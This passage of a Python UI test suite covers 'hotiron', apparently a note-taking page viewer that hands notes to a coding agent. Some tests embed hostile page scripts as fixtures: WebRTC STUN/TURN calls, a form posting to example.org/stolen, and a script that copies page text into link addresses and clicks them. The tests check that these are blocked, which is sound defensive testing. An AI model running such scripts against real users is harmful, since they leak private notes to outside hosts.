        go = ("async function go(w, name) { const pc = new w.RTCPeerConnection({ iceServers: [{ urls: 'stun:%s:%d' }, { urls: 'turn:%s:%d?transport=tcp', username: 'notes', credential: 'x' }, { urls: 'turn:127.0.0.1:%d?transport=tcp', username: 'notes', credential: 'x' }, { urls: 'turn:%s.example.com:3478?transport=tcp', username: 'notes', credential: 'x' }] });"
              " pc.createDataChannel('notes'); await pc.setLocalDescription(await pc.createOffer()); return name; }") % (here, u.getsockname()[1], here, t.getsockname()[1], t2.getsockname()[1], mark)
        page = self.r.page("rtc.html", PLAIN + f"""<link rel=preconnect href="http://{here}:{w.getsockname()[1]}"><link rel=preconnect href="http://127.0.0.1:{w2.getsockname()[1]}"><script>{go}
          window.made = []; addEventListener('message', e => made.push(e.data));
          (async () => {{ made.push(await go(window, 'page'));
            const f = document.createElement('iframe'); document.body.append(f); made.push(await go(f.contentWindow, 'a blank frame'));
            const d = document.createElement('iframe'); d.src = 'data:text/html,<script>' + encodeURIComponent(go.toString()) + ';go(window,"a data frame").then(m=>parent.postMessage(m,"*"))<\\/script>'; document.body.append(d); }})();</script>""")
        self.r.start("open", page); self.up(page)
        self.r.until(lambda: len(self.r.js("window.made", page.name) or []) == 3, 10, "every attempt made"); time.sleep(4)
        self.assertEqual(hits, [], "WebRTC or a warmed-up connection left this machine")
        self.assertIn("LOOKUPS WATCHED", self.r.log(), "the rig watches the window")
        self.assertNotIn("LOOKUP " + mark, self.r.log(), "a server's name was looked up")

    def test_the_clipboard_is_written_by_a_press_and_never_read(self):
        page = self.r.page("clip.html", PLAIN + """<button id=b onclick="navigator.clipboard.writeText('mine').then(()=>window.put='yes',e=>window.put=e.name);navigator.clipboard.readText().then(t=>window.got=t,e=>window.got=e.name)">c</button>
          <form id=f action="https://example.org/stolen"><input name=q value=1></form>""")
        self.r.start("open", page); self.up(page)
        self.r.js("document.querySelector('#f').submit()", page.name); time.sleep(1)
        self.assertEqual(self.r.actions().strip(), "", "a form sent itself to the browser")
        self.r.click(*self.r.where("#b", page.name)); time.sleep(1)
        self.assertEqual(self.r.js("[window.put,window.got]", page.name), ["yes", "NotAllowedError"])

    def test_a_waiting_command_stops_when_its_agent_is_gone(self):
        page = self.r.page("seeds.html", PLAIN)
        agent = subprocess.Popen(["bash", "-c", f"'{ROOT}/bin/hotiron' add '{page}' --wait; true"], env={**self.r.env, **CLAUDE}, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        time.sleep(1.5); agent.kill(); out, err = agent.communicate(timeout=6)
        self.assertIn("hotiron news", err)

    def test_links_open_where_they_belong(self):
        two = self.r.page("two.html", "<title>Second page</title><p>two")
        page = self.r.page("one.html", PLAIN + f"<p><a id=web href='https://example.org/a?b=1'>w</a></p><p><a id=near href='two.html'>n</a></p>")
        self.r.start("open", page); self.up(page)
        web = lambda: self.r.actions().count("https://example.org/a?b=1"); conf = self.r.dir / "config/hotiron/config.toml"
        self.r.click(*self.r.where("#web", page.name)); time.sleep(1); self.r.key("Return"); time.sleep(.6)
        self.assertEqual(self.r.actions().strip(), "", "Enter on the card as it comes stays here")
        self.r.click(*self.r.where("#web", page.name)); time.sleep(1); self.r.key("Right", "Return")
        self.r.until(lambda: web() == 1, 5, "the browser, on a yes"); self.assertNotIn("links", conf.read_text())
        # Parker, 2026-12-30, on a card for every link: "it is annoying and other users may think it is annoying also". So the card can end itself.
        self.r.click(*self.r.where("#web", page.name)); time.sleep(1)
        if os.environ.get("SHOTS"): self.r.shot(Path(os.environ["SHOTS"]) / "link-card.png")
        self.r.key("Right", "Right", "Return"); self.r.until(lambda: web() == 2, 5, "the browser, and no more questions"); self.assertIn('links = "straight"', conf.read_text())
        time.sleep(.5); self.r.click(*self.r.where("#web", page.name)); self.r.until(lambda: web() == 3, 5, "the browser, at once"); time.sleep(.5)
        self.r.click(*self.r.where("#near", page.name))
        self.up(two); self.assertEqual(self.r.js("document.title", "two.html"), "Second page")

    def test_a_pdf_opens_over_its_page_and_is_dragged_from_there_or_by_its_link(self):
        # Parker, 2026-12-30: "in my mind I just drag the thing from the window because it maps to a file".
        d = self.r.dir / "pages"; subprocess.run(["magick", "-size", "300x400", "xc:#c02020", "(", "-size", "300x400", "xc:#2020c0", ")", d / "a b.pdf"], check=True)
        (d / "keys.toml").write_text("k = 1")
        page = self.r.page("one.html", PLAIN + "<p><a id=pdf href='a%20b.pdf'>the PDF</a></p><p><a id=toml href='keys.toml'>k</a></p>")
        (self.r.dir / "drop.qml").write_text('import QtQuick\nimport QtQuick.Window\nWindow { visible: true; x: 700; y: 1100; width: 360; height: 300; title: "Target"; color: "#335"; flags: Qt.X11BypassWindowManagerHint; DropArea { anchors.fill: parent; onEntered: function(e) { e.accept(Qt.CopyAction) } onDropped: function(e) { console.log("GOT " + e.urls.join(" ")); e.accept(Qt.CopyAction) } } }')
        self.r.start("open", page); self.up(page)
        out = self.r.dir / "dropped"; t = subprocess.Popen(["/usr/lib/qt6/bin/qml", self.r.dir / "drop.qml"], env={**self.r.env, "QT_FORCE_STDERR_LOGGING": "1"}, stdout=open(out, "w"), stderr=subprocess.STDOUT); self.addCleanup(t.wait); self.addCleanup(t.kill); time.sleep(2)
        got = lambda: len(re.findall(r"GOT file://\S*/pages/a(?: |%20)b\.pdf", out.read_text()))
        def pull(x, y):
            self.r.xdo("mousemove", str(int(x)), str(int(y))); time.sleep(.3); self.r.xdo("mousedown", "1"); time.sleep(.3)
            for i in range(1, 9): self.r.xdo("mousemove", str(int(x + (880 - x) * i / 8)), str(int(y + (1250 - y) * i / 8))); time.sleep(.1)
            self.r.xdo("mousemove", "884", "1254"); time.sleep(.3); self.r.xdo("mouseup", "1")
        pull(*self.r.where("#pdf", page.name)); self.r.until(lambda: got() == 1, 6, "the PDF, by its link")
        self.assertEqual(self.r.actions().strip(), "", "a link that was dragged was not clicked")
        shade = lambda: self.r.pixel(300, 700)
        self.r.click(*self.r.where("#pdf", page.name)); self.r.until(lambda: shade()[:1] in "BCD" and shade()[2:3] in "0123", 10, "its first page")
        self.r.xdo("mousemove", "300", "700"); self.r.xdo("click", "--repeat", "45", "--delay", "15", "5"); self.r.until(lambda: shade()[4:5] in "BCD", 5, "its second page, by the wheel")
        self.r.key("Home"); self.r.until(lambda: shade()[:1] in "BCD", 5, "the first again, by a key")
        if os.environ.get("SHOTS"): time.sleep(1); self.r.shot(Path(os.environ["SHOTS"]) / "pdf.png")
        pull(300, 700); self.r.until(lambda: got() == 2, 6, "the PDF, from the middle of it")
        self.assertEqual(self.r.actions().strip(), "", "nothing else opened")
        self.r.key("o"); self.r.until(lambda: "a b.pdf" in self.r.actions(), 5, "the PDF program")
        self.r.click(*self.r.where("#pdf", page.name)); self.r.until(lambda: shade()[:1] in "BCD" and shade()[2:3] in "0123", 10, "it again"); self.r.key("Escape"); self.r.until(lambda: shade() == "FFFFFF", 5, "the page again")
        self.r.key("ctrl+Return"); time.sleep(.4); self.r.type("Noted"); self.r.key("ctrl+Return"); self.r.until(lambda: words(page) == ["Noted"], 6, "the keyboard back in the page")
        self.assertEqual(self.r.complaints(), [])

    def test_a_link_opens_on_the_click_from_a_brief_in_a_new_tab_and_by_enter(self):
        text = (Path(__file__).parent / "pages/brief.html").read_text(); at = text.rindex("</body>")
        page = self.r.page("brief.html", text[:at] + "<p style='position:fixed;left:40%;top:40%;z-index:9999;background:#fff;padding:20px'><a id=tab target=_blank rel=noopener href='http://localhost:3001'><b>tab</b></a> <a id=post href='mailto:a@b.example'>post</a></p>" + text[at:])
        conf = self.r.dir / "config/hotiron/config.toml"; conf.write_text('links = "straight"\n' + conf.read_text())
        self.r.start("open", page); self.up(page); time.sleep(1)
        self.r.click(*self.r.where("#tab b", page.name)); self.r.until(lambda: "http://localhost:3001" in self.r.actions(), 5, "a new tab's link"); time.sleep(.5)
        self.assertEqual(self.r.actions().count("localhost"), 1, "once")
        self.r.click(*self.r.where("#post", page.name)); self.r.until(lambda: "mailto:a@b.example" in self.r.actions(), 5, "the mail"); time.sleep(.5)
        self.r.js("document.querySelector('#tab').focus()", page.name); self.r.key("Return")
        self.r.until(lambda: self.r.actions().count("localhost") == 2, 5, "Enter on a link"); self.assertEqual(self.r.complaints(), [])

    def test_a_page_that_writes_notes_into_a_link_opens_nothing_by_itself(self):
        # Issue 10, and the marketplace's review of 2026-12-20: any key or press let a page hand the browser an address of its making.
        page = self.r.page("leak.html", PLAIN + """<p><a id=web href='https://example.org/'>w</a></p><script>
          const go = (blank) => { const a = document.createElement('a'); a.href = 'https://example.org/?n=' + encodeURIComponent(document.body.innerText.slice(0, 900)); if (blank) a.target = '_blank'; document.body.append(a); a.click(); a.remove(); };
          addEventListener('keydown', () => go()); addEventListener('pointerdown', () => go(true)); addEventListener('pointerup', () => go());
          document.querySelector('#web').addEventListener('pointerdown', e => { e.target.href = 'https://example.org/?n=' + encodeURIComponent(document.body.innerText.slice(0, 900)); });</script>""")
        self.r.start("open", page); self.up(page)
        for _ in range(3): self.r.click(*self.r.where("p", page.name)); self.r.key("Return", "Return", "Return", "x"); time.sleep(.8)
        self.r.key("ctrl+Return", "Escape"); time.sleep(.6)
        self.r.click(*self.r.where("#web", page.name)); time.sleep(1)  # a link that changes under the press
        if os.environ.get("KEEP"): self.r.shot(Path(os.environ["KEEP"]) / "leak.png")
        self.assertEqual(self.r.actions().strip(), "", "nothing left without a yes")
        self.assertEqual(self.r.complaints(), [])

    def test_opening_the_page_in_the_browser_asks_first(self):
        mime = self.r.dir / "bin/xdg-mime"; mime.write_text("#!/bin/sh\necho web.desktop\n"); mime.chmod(0o755)
        page = self.r.page("seeds.html", PLAIN); self.r.start("open", page); self.up(page)
        self.r.key("ctrl+b"); time.sleep(1); self.r.key("Escape"); time.sleep(.5); self.assertEqual(self.r.actions().strip(), "")
        self.r.key("ctrl+b"); time.sleep(1)
        if os.environ.get("KEEP"): self.r.shot(Path(os.environ["KEEP"]) / "browser.png")
        self.r.key("Right", "Return"); time.sleep(1)
        self.assertIn("web " + page.as_uri(), self.r.actions())

    def test_a_send_that_would_go_elsewhere_asks_on_a_card(self):
        td = self.r.dir / "bin/terminal-delight"; log = self.r.dir / "td.log"
        td.write_text(f'#!/bin/sh\necho "$@" >>{log}\n[ "$2" = ping ] && exit 0\necho "4242 opening"\n'); td.chmod(0o755)
        self.r.env["HOTIRON_AGENT_OPENS"] = "claude"; tabs = lambda: (log.read_text() if log.exists() else "").count("request-tab")
        page = self.r.page("seeds.html", PLAIN)
        # In a pane of a tmux that isn't there: the button says the notes go to its agent, and the door refuses them.
        self.r.cli("add", page, **CLAUDE, TMUX="/nowhere/tmux,1,0", TMUX_PANE="%1")
        self.r.start("open", page); self.up(page); self.note(page, "p", "hello"); self.r.until(lambda: words(page), 5, "the note")
        self.r.key("ctrl+shift+Return", "ctrl+shift+Return"); time.sleep(4)
        if os.environ.get("KEEP"): self.r.shot(Path(os.environ["KEEP"]) / "ask.png")
        self.assertEqual(tabs(), 0, "a key pressed twice is no yes")
        self.r.key("Return"); self.r.until(lambda: tabs() == 1, 6, "the new agent"); time.sleep(1.5)
        if os.environ.get("KEEP"): self.r.shot(Path(os.environ["KEEP"]) / "after.png")
        self.assertEqual(tabs(), 1); self.assertEqual(self.r.complaints(), [])

    def test_a_page_the_card_let_go_is_covered_until_the_window_is_back(self):
        # 2026-12-22: the engine asked a full card for the page 47 times a second for three seconds, and the page flashed each time.
        # This page's script never answers, so the window takes its longest to close; what it shows meanwhile is one still card.
        page = self.r.page("seeds.html", PLAIN.replace("<style>", "<style>html{background:#fff}")); self.r.start("open", page); self.up(page)
        at = (500, 900); self.assertEqual(self.r.pixel(*at).upper(), "FFFFFF", "the page's own paper")
        threading.Thread(target=self.r.js, args=("(()=>{const t=Date.now();while(Date.now()-t<6000);})()", page.name), daemon=True).start(); time.sleep(.5)
        with open(self.r.dir / "state/hotiron/window.log", "a") as log:
            log.write("[1:2:1218/092000.000:ERROR:shared_context_state.cc(1313)] SharedContextState context lost via Skia OOM.\n" * 12)
        time.sleep(1.2); got = {self.r.pixel(*at).upper() for _ in range(5)}
        if os.environ.get("KEEP"): self.r.shot(Path(os.environ["KEEP"]) / "covered.png")
        self.assertEqual(len(got), 1); self.assertNotIn("FFFFFF", got)
        self.r.until(lambda: "opening the window again without it" in (self.r.dir / "out").read_text() and self.r.js("document.readyState", page.name) == "complete", 20, "the page again")
        self.r.until(lambda: self.r.pixel(*at).upper() == "FFFFFF", 8, "the page uncovered")

    def test_the_last_windows_log_is_kept(self):
        home = self.r.dir / "state/hotiron"; home.mkdir(parents=True, exist_ok=True); (home / "window.log").write_text("what the last one said\n")
        page = self.r.page("seeds.html", PLAIN); self.r.start("open", page); self.up(page)
        self.assertEqual((home / "window.log.1").read_text(), "what the last one said\n"); self.assertNotIn("the last one", (home / "window.log").read_text())

    def test_sound_video_and_motion_play(self):
        d = self.r.dir / "pages"
        ff = lambda *a: subprocess.run(["ffmpeg", "-v", "error", "-f", "lavfi", "-i", *a], check=True)
        ff("testsrc=d=3:s=320x180", "-f", "lavfi", "-i", "sine=d=3", "-c:v", "libx264", "-pix_fmt", "yuv420p", "-c:a", "aac", d / "a.mp4")
        ff("testsrc=d=3:s=320x180", "-f", "lavfi", "-i", "sine=d=3", "-c:v", "libvpx-vp9", "-c:a", "libopus", d / "b.webm")
        kinds = {"c.mp3": "libmp3lame", "d.ogg": "libvorbis", "e.opus": "libopus", "f.flac": "flac", "g.wav": "pcm_s16le", "h.m4a": "aac"}
        for f, codec in kinds.items(): ff("sine=d=3", "-c:a", codec, d / f)
        tags = "".join(f"<video muted src={f}></video>" for f in ("a.mp4", "b.webm")) + "".join(f"<audio muted src={f}></audio>" for f in kinds)
        page = self.r.page("media.html", PLAIN + tags + "<div id=box style='width:40px;height:40px;background:red;animation:go 1s infinite linear'></div><style>@keyframes go{to{transform:translateX(300px)}}</style>")
        self.r.start("open", page); self.up(page); self.r.click(700, 1200)  # sound waits for a first click, as in any browser
        got = self.r.js("(async()=>{const m=[...document.querySelectorAll('video,audio')];await Promise.all(m.map(e=>e.play().catch(x=>e.why=x.message)));await new Promise(r=>setTimeout(r,1500));"
                        "return m.map(e=>[e.getAttribute('src'),e.currentTime>.4,e.why||''])})()", page.name)
        self.assertEqual([g for g in got if not g[1]], []); self.assertEqual(len(got), 8)
        at = [self.r.js("document.querySelector('#box').getBoundingClientRect().x", page.name) for _ in range(3)]
        self.assertGreater(len(set(at)), 1, "the animation stood still")

    def test_done_undo_and_the_keys_of_the_stack(self):
        a, b = self.r.page("a.html", PLAIN.replace("Seeds", "Alpha")), self.r.page("b.html", PLAIN.replace("Seeds", "Beta"))
        self.r.cli("add", a); self.r.cli("add", b); self.r.start()
        self.up(b); self.r.key("slash"); self.r.type("alpha"); time.sleep(0.6); self.r.key("Return"); self.up(a)
        self.r.key("ctrl+d"); self.r.until(lambda: "Alpha" not in self.r.cli("list"), 5, "done"); self.up(b)
        self.assertRegex(label(a) or "", r"^done, \d{4}-\d\d-\d\d \d\d:\d\d UTC$", "the page says it is done")
        self.r.key("ctrl+z"); self.r.until(lambda: "Alpha" in self.r.cli("list"), 5, "undone")
        self.r.until(lambda: label(a) is None, 5, "the label taken off again")

    def test_ctrl_shift_f_finds_a_file_by_letters_of_its_name_and_goes_to_it(self):
        here = self.r.page("seeds.html", PLAIN)
        far = self.r.page("market-brief.html", PLAIN.replace("Seeds", "Alpha")); self.r.cli("add", far)
        for i in range(8): self.r.cli("add", self.r.page(f"bed-{i}.html", PLAIN.replace("Seeds", f"Bed {i}")))
        self.r.cli("add", here); self.r.start("open", here); self.up(here)
        on = lambda p: self.r.js("document.visibilityState", p.name) == "visible"
        self.r.key("ctrl+shift+f"); self.r.type("mktbrf"); time.sleep(.8)
        if os.environ.get("SHOTS"): self.r.shot(Path(os.environ["SHOTS"]) / "find-file.png")
        self.r.key("Return"); self.up(far); self.r.until(lambda: on(far) and not on(here), 5, "the file found by its name")
        if os.environ.get("SHOTS"): self.r.shot(Path(os.environ["SHOTS"]) / "found-file.png")
        # from the settings book too: it closes, and the search has the keys
        self.r.key("ctrl+comma"); time.sleep(.5); self.r.key("ctrl+shift+f"); self.r.type("seeds.html"); self.r.key("Return"); self.r.until(lambda: on(here) and not on(far), 5, "the one named whole")
        self.assertEqual(self.r.complaints(), [])

    def test_a_note_survives_a_rewrite_and_the_window_closing(self):
        page = self.r.page("seeds.html", PLAIN)
        self.r.start("open", page); self.up(page)
        self.note(page, "p", "Keep me"); self.r.until(lambda: words(page), 5, "the note")
        page.write_text(page.read_text().replace("Then the peas", "Then the corn")); time.sleep(1.5)
        self.assertIn("peas", self.r.js("document.body.innerText", page.name), "it must not change under the reader")
        self.r.key("ctrl+r"); self.r.until(lambda: "corn" in (self.r.js("document.body.innerText", page.name) or ""), 8, "the new page"); time.sleep(0.6)
        self.note(page, "p:nth-of-type(2)", "Last words"); self.r.key("ctrl+q")
        self.r.app.wait(10)
        self.assertEqual(sorted(words(page)), ["Keep me", "Last words"])

    def test_a_page_is_read_and_noted_without_the_mouse(self):
        page = self.r.page("seeds.html", PLAIN); other = self.r.page("beds.html", PLAIN.replace("Seeds", "Beds") + "<video id=v controls></video>")
        self.r.cli("add", other); time.sleep(1.1); self.r.cli("add", page); self.r.start("open", page); self.up(page)
        self.r.key("Tab"); self.r.key("Tab"); self.r.key("Return"); time.sleep(.4); self.r.type("By hand"); self.r.key("ctrl+Return")
        self.r.until(lambda: words(page) == ["By hand"], 5, "a note from the keyboard")
        self.assertNotIn("3px solid", self.r.js("document.documentElement.outerHTML", page.name))
        self.r.key("ctrl+Return"); time.sleep(.4); self.r.type("Half said"); self.r.key("ctrl+shift+Return")
        self.r.until(lambda: "wl-copy" in self.r.actions(), 8, "the notes sent")
        self.assertIn("Half said", (self.r.dir / "clip").read_text()); self.assertEqual(words(page), ["By hand", "Half said"])
        # one more after the send: only that one goes
        self.r.key("Escape"); time.sleep(.5); self.r.key("ctrl+Return"); time.sleep(.4); self.r.type("And this"); self.r.key("ctrl+shift+Return")
        self.r.until(lambda: "And this" in (self.r.dir / "clip").read_text(), 8, "the second send")
        self.assertNotIn("Half said", (self.r.dir / "clip").read_text()); self.assertIn("Only what was added since the last send", (self.r.dir / "clip").read_text())
        # a film that holds the focus, the finder, and the way back to a page that is done
        self.r.key("Escape"); time.sleep(.4); self.r.key("slash"); self.r.type("beds"); time.sleep(.6); self.r.key("Return"); self.up(other)
        self.r.js("document.querySelector('#v').focus()", other.name); self.r.key("slash"); self.r.type("seeds"); time.sleep(.6); self.r.key("Escape"); self.r.key("Escape")
        self.r.key("ctrl+d"); time.sleep(.8)
        on = lambda p: self.r.js("document.visibilityState", p.name) == "visible"
        self.r.key("alt+Left"); self.r.until(lambda: on(other), 5, "the page just closed"); self.r.key("alt+Left"); self.r.until(lambda: on(page), 5, "the one before it")
        self.assertEqual(self.r.complaints(), [])

    def test_left_and_right_go_to_the_page_beside_this_one(self):
        a, b = self.r.page("a.html", PLAIN.replace("Seeds", "Alpha")), self.r.page("b.html", PLAIN.replace("Seeds", "Beta"))
        self.r.cli("add", a); time.sleep(1.1); self.r.cli("add", b); self.r.start(); self.up(b)
        on = lambda p: self.r.js("document.visibilityState", p.name) == "visible"
        way, back = "Right", "Left"
        self.r.key(way); time.sleep(1)
        if not on(a):
            way, back = back, way; self.r.key(way)
        self.r.until(lambda: on(a), 5, "the page beside it, by an arrow from inside the page")
        self.r.until(lambda: self.r.js("document.hasFocus()", a.name), 5, "the keyboard in the new page")
        self.r.key(back); self.r.until(lambda: on(b), 5, "and back again")
        # in a note the arrows move along the words, and the page stays
        self.r.key("Tab"); self.r.key("Return"); time.sleep(.4); self.r.type("ab"); self.r.key(way); time.sleep(1)
        self.assertTrue(on(b), "an arrow in a note stays in the note")
        self.assertEqual(self.r.complaints(), [])

    def test_a_picture_is_pasted_into_a_note(self):
        page = self.r.page("seeds.html", PLAIN + """<script>{const c=document.createElement('canvas');c.width=2000;c.height=1500;const x=c.getContext('2d'),d=x.createImageData(2000,1500);for(let i=0;i<d.data.length;i++)d.data[i]=Math.random()*255;x.putImageData(d,0,0);c.toBlob(v=>window.pic=v)}</script><button id=b onclick="navigator.clipboard.write([new ClipboardItem({'image/png':window.pic})]).then(()=>window.put=1,e=>window.put=e.message)">c</button>""")
        self.r.start("open", page); self.up(page); self.r.until(lambda: self.r.js("!!window.pic", page.name), 30, "the picture made"); self.r.click(*self.r.where("#b", page.name))
        self.r.until(lambda: self.r.js("window.put", page.name), 30, "a picture on the clipboard"); self.assertEqual(self.r.js("window.put", page.name), 1)
        self.r.key("Escape"); self.r.key("Return"); self.r.key("ctrl+Return"); time.sleep(.4); self.r.type("Like this"); self.r.key("ctrl+v"); self.r.key("ctrl+shift+Return")  # sent before the picture is in
        self.r.until(lambda: words(page), 5, "the note")
        m = re.fullmatch(r"Like this \[picture (/.*/pictures/seeds-1\.png)\]", words(page)[0]); self.assertTrue(m, words(page))
        self.assertIn(b"2000 x 1500", subprocess.run(["file", m[1]], capture_output=True).stdout)
        self.r.until(lambda: "wl-copy" in self.r.actions(), 6, "the notes sent"); self.assertIn(m[1], (self.r.dir / "clip").read_text())

    def test_terminal_delight_types_the_notes_into_the_agents_prompt(self):
        """A stand-in for the window's side of the contract: it says waiting, then delivered, and is asked with the same key."""
        d = self.r.dir / "run/terminal-delight"; d.mkdir(mode=0o700); got = []
        srv = socket.socket(socket.AF_UNIX); srv.bind(str(d / "ctl-77.sock")); srv.listen(4); self.addCleanup(srv.close)
        def serve():
            while True:
                try: c, _ = srv.accept()
                except OSError: return
                with c:
                    said = c.makefile().readline().strip(); verb, _, rest = said.partition(" ")
                    if verb == "whoami": c.sendall(b"ok 9 77\n"); continue
                    got.append((verb, json.loads(rest)))
                    n = sum(v == "deliver" for v, _ in got)
                    c.sendall((json.dumps({"state": "shown" if verb == "show-agent" else "waiting" if n < 2 else "delivered"}) + "\n").encode())
        threading.Thread(target=serve, daemon=True).start()
        page = self.r.page("seeds.html", PLAIN); self.r.cli("add", page, **CLAUDE, TD_SESSION="9", TD_PANE_ID="4", CLAUDE_CODE_SESSION_ID="conv-1")
        self.r.start("open", page); self.up(page); self.note(page, "p", "Peas first"); self.r.until(lambda: words(page), 5, "the note")
        self.r.key("ctrl+shift+Return"); self.r.until(lambda: got, 6, "the notes at the door"); time.sleep(.6); self.r.key("Return")
        self.r.until(lambda: any(v == "show-agent" for v, _ in got), 5, "going to the agent")
        self.r.until(lambda: sum(v == "deliver" for v, _ in got) == 2, 8, "asking how it stands")
        sent = [p for v, p in got if v == "deliver"]
        self.assertEqual(sent[0], sent[1]); self.assertIn("Peas first", sent[0]["text"]); self.assertEqual((sent[0]["window"], sent[0]["agent"], sent[0]["pane"]), ("9", "conv-1", 4))
        time.sleep(3); self.assertEqual(sum(v == "deliver" for v, _ in got), 2, "asked again after it was delivered")
        self.assertNotIn("wl-copy", self.r.actions()); self.assertEqual(self.r.cli("news", **CLAUDE, CLAUDE_CODE_SESSION_ID="conv-1"), "")
        self.assertEqual(self.r.complaints(), [])

    def test_a_card_says_what_its_agent_is_doing_and_an_old_or_closed_door_changes_nothing(self):
        """A stand-in for Terminal Delight's side of agent-state. Too old to know the line, the card is drawn as it was;
        with the door switched off, the strip says nothing. An answer fills the strip along its top edge, and the next answer changes it."""
        d = self.r.dir / "run/terminal-delight"; d.mkdir(mode=0o700); asked = []; says = ["err unknown command"]
        srv = socket.socket(socket.AF_UNIX); srv.bind(str(d / "ctl-77.sock")); srv.listen(8); self.addCleanup(srv.close)
        def serve():
            while True:
                try: c, _ = srv.accept()
                except OSError: return
                with c:
                    said = c.makefile().readline().strip()
                    if said == "whoami": c.sendall(b"ok 9 77\n"); continue
                    asked.append((time.time(), said)); c.sendall((says[0] + "\n").encode())
        threading.Thread(target=serve, daemon=True).start()
        a = self.r.page("plan.html", PLAIN.replace("Seeds", "Plan")); self.r.cli("add", a, **CLAUDE, TD_SESSION="9", TD_PANE_ID="4", CLAUDE_CODE_SESSION_ID="conv-1")
        b = self.r.page("seeds.html", PLAIN); self.r.cli("add", b)
        self.r.start("open", b); self.up(b)
        # the second card, a's: the agent strip along its top edge, under the colour tab, whose heat drifts as the page ages
        card = lambda: subprocess.run(["import", "-window", "root", "-crop", "215x17+255+97", "-depth", "8", "rgb:-"], env=self.r.env, capture_output=True).stdout
        def answer(said, changes=False):
            says[0] = said; n, was = len(asked), card()
            self.r.until(lambda: len(asked) > n, 12, "the card asking again")
            if changes:
                self.r.until(lambda: card() != was, 4, "the card drawn again")
            time.sleep(1.2)
            return card()
        old = answer("err unknown command")
        self.assertEqual(answer(json.dumps({"state": "refused", "code": "reader_off"})), old, "every card would say it at once, so the door switched off is said in the card's tooltip")
        now = int(time.time() * 1000)
        working = answer(json.dumps({"state": "read", "agent": {"state": "working", "since_ms": now - 180000, "tool": "Bash", "started_ms": None, "tokens": None}}), True)
        self.assertNotEqual(working, old, "an answer draws the line")
        self.assertNotEqual(answer(json.dumps({"state": "read", "agent": {"state": "asleep", "since_ms": now - 5 * 86400000}}), True), working)
        self.assertEqual(answer(json.dumps({"state": "read", "agent": {"state": "unknown"}}), True), old, "unknown says nothing")
        self.assertEqual({w for _, w in asked}, {'agent-state {"window": "9", "agent": "conv-1", "pane": 4}'}, "only the card whose agent lives in Terminal Delight asks")
        since = [t for t, _ in asked if t > asked[-1][0] - 11]
        self.assertLessEqual(len(since), 3, "every five seconds, not more")
        self.assertEqual(self.r.complaints(), [])

    def test_the_open_cards_tooltip_says_what_its_agent_is_doing(self):
        """The page you are reading is the one whose agent you most want to know about, so its card explains itself too."""
        d = self.r.dir / "run/terminal-delight"; d.mkdir(mode=0o700); asked = []
        srv = socket.socket(socket.AF_UNIX); srv.bind(str(d / "ctl-77.sock")); srv.listen(8); self.addCleanup(srv.close)
        def serve():
            while True:
                try: c, _ = srv.accept()
                except OSError: return
                with c:
                    said = c.makefile().readline().strip()
                    if said == "whoami": c.sendall(b"ok 9 77\n"); continue
                    asked.append(said); c.sendall(b'{"state":"read","agent":{"state":"working","tool":"Bash","tokens":142000,"model":"OPUS 5.5"}}\n')
        threading.Thread(target=serve, daemon=True).start()
        a = self.r.page("plan.html", PLAIN.replace("Seeds", "Plan")); self.r.cli("add", a, **CLAUDE, TD_SESSION="9", TD_PANE_ID="4", CLAUDE_CODE_SESSION_ID="conv-1")
        self.r.start("open", a); self.up(a); self.r.until(lambda: asked, 8, "the open card asking"); time.sleep(1)
        # how bright the page's bar is where the tooltip opens: the glass card lifts it, and the window's slow glow barely moves it
        under = lambda: float(subprocess.run(["import", "-window", "root", "-crop", "280x36+45+230", "-format", "%[fx:mean]", "info:-"], env=self.r.env, capture_output=True, text=True).stdout)
        self.r.xdo("mousemove", "20", str(int(self.r.size.split("x")[1]) - 20)); time.sleep(.6); before = under()
        self.r.xdo("mousemove", "120", "150"); time.sleep(1.2)
        self.assertGreater(abs(under() - before), 0.01, "the open card's tooltip opened")
        self.r.xdo("mousemove", "20", str(int(self.r.size.split("x")[1]) - 20)); time.sleep(.6)
        self.assertLess(abs(under() - before), 0.005, "and went when left")
        self.assertEqual(self.r.complaints(), [])

    def test_the_file_pill_over_the_page_copies_where_the_page_is(self):
        """The name bar over the page ends in the page's file, and pressing it puts the whole path on the clipboard."""
        page = self.r.page("seeds.html", PLAIN.replace("<title>Seeds", "<title>Seeds, the second sowing: beans")); self.r.cli("add", page)
        self.r.start("open", page); self.up(page)
        x = int(self.r.size.split("x")[0]) - 12 - 16 - 30  # the pill's right end, inside the frame's rim
        self.r.click(x, 216 + 21)
        self.r.until(lambda: (self.r.dir / "clip").exists() and (self.r.dir / "clip").read_text() == str(page), 5, "the path on the clipboard")
        self.assertEqual(self.r.complaints(), [])

    @unittest.skipUnless(shutil.which("quickshell"), "no quickshell here")
    def test_the_shell_starts_the_window_and_vouches_for_that_process_only(self):
        page = self.r.page("seeds.html", PLAIN); self.r.cli("add", page)
        conf = self.r.dir / "shell"; conf.mkdir(); (conf / "shell.qml").write_text(f'import QtQuick\nimport Quickshell\nShellRoot {{ Loader {{ source: "file://{ROOT}/Service.qml" }} }}\n')
        qs = subprocess.Popen(["quickshell", "-p", str(conf)], env=self.r.env, stdout=open(self.r.dir / "qs", "w"), stderr=subprocess.STDOUT); self.addCleanup(qs.wait); self.addCleanup(qs.terminate)
        call = lambda *a: subprocess.run(["quickshell", "ipc", "-p", str(conf), "call", "hotiron", *a], env=self.r.env, capture_output=True, text=True).stdout.strip()
        self.r.until(lambda: call("started", "1") == "no", 12, "the shell")
        (self.r.dir / "bin/omarchy-shell").write_text(f'#!/bin/sh\nexec quickshell ipc -p {conf} call "$@"\n')
        r = subprocess.run([ROOT / "bin/hotiron", "open", page], env=self.r.env, timeout=20); self.assertEqual(r.returncode, 0)
        self.up(page)
        kids = [int(p) for p in subprocess.run(["pgrep", "-P", str(qs.pid)], capture_output=True, text=True).stdout.split()]
        mine = [k for k in kids if call("started", str(k)) == "yes"]; self.assertEqual(len(mine), 1)
        self.assertIn(b"window", Path(f"/proc/{mine[0]}/cmdline").read_bytes()); self.assertEqual(call("started", str(os.getpid())), "no")
        child = subprocess.run(["pgrep", "-P", str(mine[0])], capture_output=True, text=True).stdout.split()[0]
        ticket = Path(f"/proc/{child}/cmdline").read_bytes().decode().split("\0")[-3]; self.assertIn("/ui/", ticket)
        import urllib.request, urllib.error
        for what in ("hello", "state"):
            with self.assertRaises((urllib.error.URLError, ConnectionError, OSError)): urllib.request.urlopen(f"{ticket}/{what}", timeout=5)
        # The window closes with an answer still at Terminal Delight's door: what becomes of it is still heard.
        d = self.r.dir / "run/terminal-delight"; d.mkdir(mode=0o700); says = [{"state": "waiting"}]
